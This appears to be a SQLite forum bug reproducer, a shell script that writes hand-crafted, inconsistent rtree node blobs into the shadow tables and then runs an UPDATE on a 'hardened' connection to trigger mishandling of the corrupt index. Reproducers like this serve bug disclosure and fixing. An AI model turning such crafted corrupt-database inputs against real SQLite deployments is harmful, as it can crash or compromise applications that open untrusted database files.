# Source: SQLite forum 2026-12-01T10:50:37Z (public domain), issue 7 reproducer
.bail off
.open corrupt_b2_08.db
.dbconfig defensive off
CREATE VIRTUAL TABLE rt USING rtree(id, x1, x2);
INSERT INTO rt VALUES(1, 0, 10);
INSERT INTO rt VALUES(2, 0, 10);
DELETE FROM rt_node;
DELETE FROM rt_rowid;
DELETE FROM rt_parent;
INSERT INTO rt_node VALUES(1, unhex(
   '00010003' ||
   '00000000000000030000000000000000' ||
   '00000000000000040000000000000000' ||
   '00000000000000010000000000000000' ||
   hex(zeroblob(968))
));
INSERT INTO rt_node VALUES(3, unhex(
   '00000002' ||
   '00000000000000020000000000000000' ||
   '00000000000000010000000000000000' ||
   hex(zeroblob(984))
));
INSERT INTO rt_node VALUES(2, unhex(
   '00000001' ||
   '00000000000000020000000000000000' ||
   hex(zeroblob(1000))
));
INSERT INTO rt_parent VALUES(2, 3);
INSERT INTO rt_parent VALUES(3, 1);
INSERT INTO rt_rowid VALUES(2, 2);
INSERT INTO rt_rowid VALUES(1, 1);

-- Reopen corrupt_b2_08.db in a fresh hardened connection:
.open corrupt_b2_08.db
.dbconfig defensive on
.dbconfig trusted_schema off
UPDATE OR REPLACE rt SET id = 2 WHERE id = 1;
